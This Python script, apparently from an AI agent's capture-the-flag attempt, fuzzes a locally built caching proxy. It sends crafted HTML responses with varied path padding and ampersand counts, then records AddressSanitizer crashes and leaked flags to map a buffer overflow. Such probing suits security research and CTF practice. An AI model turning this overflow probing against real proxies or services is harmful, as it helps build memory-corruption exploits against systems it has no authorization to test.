#!/usr/bin/env python3
from __future__ import annotations

import os
import re
import socket
import subprocess
import threading
import time
from pathlib import Path


ROOT = Path("/work")
ATT = ROOT / "solve" / "attempt-codex-03"
PROXY = ATT / "cache-asan-build" / "P1gROXY"
OUT = ATT / "cache_overflow_geometry"
LOG = ATT / "cache_overflow_geometry.log"


def response_for(port: int, path_pad: int, amps: int) -> bytes:
    path = b"/" + b"A" * path_pad + b"&" * amps + b"/GEO_MARKER"
    body = f'<html><a href="http://127.0.0.1:{port}'.encode() + path + b'">x</a><p>END_MARKER</p></html>'
    return (
        b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nCache-Control: public\r\n"
        + b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body
    )


def serve_once(port: int, resp: bytes) -> threading.Thread:
    def run() -> None:
        with socket.socket() as s:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("127.0.0.1", port))
            s.listen(1)
            conn, _ = s.accept()
            with conn:
                conn.recv(8192)
                conn.sendall(resp)
                time.sleep(0.05)
    t = threading.Thread(target=run, daemon=True)
    t.start()
    return t


def fetch(port: int) -> bytes:
    out = bytearray()
    with socket.create_connection(("127.0.0.1", port), timeout=2) as s:
        s.settimeout(2)
        s.sendall(b"GET /overflow HTTP/1.1\r\nHost: edge.local\r\nAccept: text/html\r\nConnection: close\r\n\r\n")
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            out += c
    return bytes(out)


def one(idx: int, pad: int, amps: int) -> str:
    backend_port = 23100 + idx
    proxy_port = 24100 + idx
    serve_once(backend_port, response_for(backend_port, pad, amps))
    env = os.environ.copy()
    env.update({
        "P1GROXY_LISTEN_HOST": "127.0.0.1",
        "P1GROXY_LISTEN_PORT": str(proxy_port),
        "P1GROXY_UPSTREAM_HOST": "127.0.0.1",
        "P1GROXY_UPSTREAM_PORT": str(backend_port),
        "P1GROXY_SOCKET_TIMEOUT_SECONDS": "2",
        "ASAN_OPTIONS": "abort_on_error=1:detect_leaks=0:symbolize=1",
    })
    proc = subprocess.Popen([str(PROXY)], cwd=ATT, env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    time.sleep(0.2)
    try:
        try:
            resp = fetch(proxy_port)
        except Exception as e:
            resp = f"CLIENT_ERROR {type(e).__name__}: {e}".encode()
        time.sleep(0.15)
    finally:
        rc = proc.poll()
        if rc is None:
            proc.terminate()
            try:
                proc.wait(timeout=1)
            except subprocess.TimeoutExpired:
                proc.kill()
        log = proc.stdout.read() if proc.stdout else b""
    case = OUT / f"{idx:03d}_pad{pad}_amps{amps}"
    case.mkdir(parents=True, exist_ok=True)
    (case / "client.bin").write_bytes(resp)
    (case / "proxy.log").write_bytes(log)
    first = resp.split(b"\r\n", 1)[0].decode("latin1", "replace")
    href = re.search(br'href="([^"]*)"', resp)
    href_len = len(href.group(1)) if href else -1
    asan = b"ERROR: AddressSanitizer" in log or b"runtime error:" in log
    flaggy = b"R3CTF{" in resp or b"r3ctf{" in resp or b"R3CTF{" in log
    nul = b"\x00" in resp
    return f"idx={idx:03d} pad={pad:02d} amps={amps:02d} rc={rc} first={first!r} href_len={href_len} asan={asan} nul={nul} flaggy={flaggy} resp_len={len(resp)} log_len={len(log)}"


def main() -> int:
    OUT.mkdir(parents=True, exist_ok=True)
    if not PROXY.exists():
        raise SystemExit(f"missing {PROXY}; run probe_cache_overflow_primitive.py first")
    lines = []
    idx = 0
    for pad in [0, 1, 2, 3, 4, 7, 8, 12, 16, 24, 32, 48]:
        for amps in [1, 2, 3, 4, 5, 6, 8, 12, 16, 24, 32, 48, 64]:
            lines.append(one(idx, pad, amps))
            idx += 1
    LOG.write_text("\n".join(lines) + "\n")
    print(LOG.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
